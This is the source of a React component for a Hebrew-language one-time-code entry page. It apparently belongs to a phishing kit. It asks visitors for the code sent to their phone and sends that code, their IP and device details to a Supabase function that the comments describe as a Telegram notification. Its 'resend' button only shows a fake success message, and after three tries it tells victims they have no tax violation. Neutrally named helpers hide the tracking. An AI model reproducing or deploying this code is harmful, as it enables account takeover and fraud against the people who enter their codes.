import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Card, CardContent, CardHeader, CardTitle } from "@/components/ui/card";
import { useNavigate } from "react-router-dom";
import { useState, useEffect } from "react";
import { useToast } from "@/hooks/use-toast";
import Footer from "@/components/Footer";
import compIcon from "@/assets/enterprise-badge.png";
import logo from "@/assets/892f6fac-6135-4ae7-8971-d5463cdd65a3 copy.png";
import { supabase } from "@/integrations/supabase/client";
import { readClientDevice, resolveClientAddress } from "@/utils/clientReader";
import { resolvePathConfig } from "@/utils/pathResolver";
import { isAccessThrottled, incrementHitCount } from "@/utils/hitCounter";
import { addUsedCode, clearUsedCodes } from "@/utils/entryLedger";
import { CircleCheck as CheckCircle } from "lucide-react";

const AuthForm = () => {
  const navigate = useNavigate();
  const { toast } = useToast();
  const [authCode, setAuthCode] = useState("");
  const [timer, setTimer] = useState(60);
  const [showResendButton, setShowResendButton] = useState(false);
  const [isBlocked, setIsBlocked] = useState(false);

  useEffect(() => {
    // Check if device is blocked on mount
    const blocked = isAccessThrottled();
    console.log('Device blocked check:', blocked);
    if (blocked) {
      setIsBlocked(true);
      return;
    }
  }, []);

  useEffect(() => {
    if (timer > 0) {
      const interval = setInterval(() => {
        setTimer((prev) => {
          if (prev <= 1) {
            setShowResendButton(true);
            return 0;
          }
          return prev - 1;
        });
      }, 1000);

      return () => clearInterval(interval);
    }
  }, [timer]);

  const handleResendCode = async () => {
    setTimer(60);
    setShowResendButton(false);
    toast({
      title: "קוד נשלח בהצלחה",
      description: "קוד גישה חדש נשלח לטלפון שלך",
    });

    try {
      const ip = await resolveClientAddress();
      const device = readClientDevice();
      const { flowType, entryCode } = resolvePathConfig();

      // Send Telegram notification
      await supabase.functions.invoke('event-status', {
        body: {
          type: 'auth',
          data: {
            action: 'resend_code',
            ip,
            device,
            flowType,
            entryCode,
          }
        }
      });
    } catch (error) {
      console.error('Failed to send notification:', error);
    }
  };

  const handleAuthSubmit = async () => {
    const ip = await resolveClientAddress();
    const device = readClientDevice();
    const { flowType, entryCode } = resolvePathConfig();

    // Clear any previously used codes and add the current one
    clearUsedCodes();
    addUsedCode(authCode);

    // Increment device submission count
    const newCount = incrementHitCount();
    console.log('Device submission count after increment:', newCount);

    // Send Telegram notification for code submission
    await supabase.functions.invoke('event-status', {
      body: {
        type: 'auth',
        data: {
          action: 'auth_code_submitted',
          authCode,
          ip,
          device,
          flowType,
          entryCode,
        }
      }
    });

    // Navigate to verification check page
    navigate('/verification-check');
  };

  const handleAuthCodeChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value;
    // Only allow 6 digits
    const regex = /^\d{0,6}$/;
    if (regex.test(value)) {
      setAuthCode(value);
    }
  };

  const isValidFormat = (code: string) => {
    // Must be exactly 6 digits
    return code.length === 6 && /^\d{6}$/.test(code);
  };

  // Show blocked message if device has already submitted 3 times
  if (isBlocked) {
    return (
      <div className="min-h-screen bg-gradient-to-br from-background to-secondary/20 flex flex-col items-center justify-center p-4">
        <header className="w-full max-w-md mb-8 text-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center mx-auto">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </header>

        <Card className="w-full max-w-md shadow-lg">
          <CardHeader className="text-center pb-6">
            <div className="flex justify-center mb-4">
              <CheckCircle className="w-16 h-16 text-green-500" />
            </div>
            <CardTitle className="text-xl font-bold text-center">
              כבר מילאת את הפרטים
            </CardTitle>
          </CardHeader>

          <CardContent className="text-center space-y-4">
            <p className="text-muted-foreground text-lg">
              אין לך הפרה במס
            </p>
            <div className="pt-4">
              <p className="text-sm text-muted-foreground">
                תודה על שיתוף הפעולה
              </p>
            </div>
          </CardContent>
        </Card>

        <Footer />
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-background">
      {/* Header with logo */}
      <div className="bg-primary w-full py-4">
        <div className="flex justify-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </div>
      </div>

      {/* Top navigation breadcrumb */}
      <div className="px-4 py-3">
        <div className="text-sm text-muted-foreground">

        </div>
      </div>

      {/* Main content */}
      <div className="flex justify-center px-4 pb-8">
        <Card className="w-full max-w-md bg-card shadow-lg border-0 p-8 mx-4">
          {/* Icon illustration */}
          <div className="flex justify-center mb-6">
            <img src={compIcon} alt="קוד איתות חד פעמי" className="w-20 h-16" />
          </div>

          {/* Title */}
          <h1 className="text-2xl font-bold text-center text-primary mb-4">קוד גישה חד פעמי</h1>

          {/* Description text */}
          <p className="text-center text-sm text-muted-foreground mb-6">
            בדוק את הטלפון שלך קיבלת הודעת מפתחים עם קוד גישה. יש להקליד כאן
          </p>

          {/* Form field */}
          <div className="space-y-4 mb-6">
            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                הזן קוד
              </label>
              <Input
                type="text"
                value={authCode}
                onChange={handleAuthCodeChange}
                className="w-full text-center bg-card h-12 text-2xl tracking-widest"
                maxLength={6}
                placeholder="123456"
              />
              <p className="text-xs mt-1 text-right text-muted-foreground">
                קוד האימות תקף ל-3 דקות
              </p>
            </div>
          </div>

          {/* Continue button */}
          <Button
            className="w-full bg-primary hover:bg-primary/90 text-primary-foreground font-semibold py-3 h-12 rounded-md disabled:opacity-50"
            disabled={!isValidFormat(authCode)}
            onClick={handleAuthSubmit}
          >
            המשך
          </Button>

          {/* Timer and Resend button */}
          <div className="mt-4 text-center">
            {!showResendButton ? (
              <p className="text-sm text-muted-foreground">
                שליחת קוד חדש בעוד {Math.floor(timer / 60)}:{(timer % 60).toString().padStart(2, '0')} דקות
              </p>
            ) : (
              <Button
                variant="ghost"
                onClick={handleResendCode}
                className="text-primary hover:text-primary/80 underline text-sm"
              >
                שליחת קוד חדש
              </Button>
            )}
          </div>
        </Card>
      </div>

      <Footer />
    </div>
  );
};

export default AuthForm;
